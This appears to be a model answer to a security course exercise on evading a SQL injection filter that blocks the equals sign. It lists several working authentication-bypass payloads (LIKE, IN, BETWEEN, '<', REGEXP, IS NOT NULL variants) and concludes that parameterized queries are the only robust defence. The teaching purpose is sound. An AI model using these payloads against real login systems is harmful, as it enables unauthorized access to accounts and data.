# Question B.4: Defeating a Check for the Equals Sign (`=`)

## The Defence

The web service now rejects any input containing the equals sign `=`. This defeats injections like `' OR '1' = '1` and `' OR 'a' = 'a`.

## How the Defence Can Be Defeated

The filter is brittle because the attacker can replace the `=` operator with semantically equivalent SQL constructs that achieve the same bypass effect without ever using the equals sign.

### 1. Use the `LIKE` Operator

The `LIKE` operator in SQL performs pattern matching and behaves identically to `=` when no wildcards are used:

```sql
' OR '1' LIKE '1
```
or
```sql
' OR 'a' LIKE 'a
```

If the query is `WHERE username = '' OR '1' LIKE '1 --'`, the condition `'1' LIKE '1'` evaluates to `TRUE`, and the entire `WHERE` clause is true — exactly the same effect as the original injection.

### 2. Use the `IN` Clause

The `IN` clause tests membership in a list and can serve the same purpose:

```sql
' OR '1' IN ('1')
```
or
```sql
' OR 'a' IN ('a')
```

The condition `'1' IN ('1')` evaluates to `TRUE`, bypassing authentication identically.

### 3. Use `BETWEEN`

`BETWEEN` defines a range check:

```sql
' OR 'a' BETWEEN 'a' AND 'z'
```

Since `'a'` falls within the range `['a', 'z']`, this evaluates to `TRUE`.

### 4. Use Alternative Comparison Operators

Operators such as `<` and `>` do not contain `=` and can be combined:

```sql
' OR 'a' < 'b'
```

Since `'a' < 'b'` evaluates to `TRUE`, this achieves the same bypass. More generally:

```sql
' OR '1' < '2'
```

### 5. Use `REGEXP` / `RLIKE` (MySQL)

The `REGEXP` operator tests whether a string matches a regular expression:

```sql
' OR 'a' REGEXP 'a'
```

The string `'a'` matches the regex `'a'`, so this evaluates to `TRUE`.

### 6. Use `IS` with `NULL` or Boolean Logic

In some contexts:

```sql
' OR 1 IS NOT NULL
```

Since `1 IS NOT NULL` evaluates to `TRUE`, this bypasses the condition.

## Why This Is Inevitable

Every relational operator (`=`, `<>`, `<`, `>`, `<=`, `>=`, `LIKE`, `IN`, `BETWEEN`, `REGEXP`, `IS`) is a way to express a logical condition. Any finite blacklist of forbidden substrings or characters can always be evaded by choosing a different, semantically equivalent operator or expression. The space of possible SQL expressions is **open-ended**.

The only robust defence remains **parameterized queries** (prepared statements), which separate the SQL structure from user-supplied data. With parameterization, none of these alternatives matter — the database treats all user input strictly as data values, making SQL injection structurally impossible.
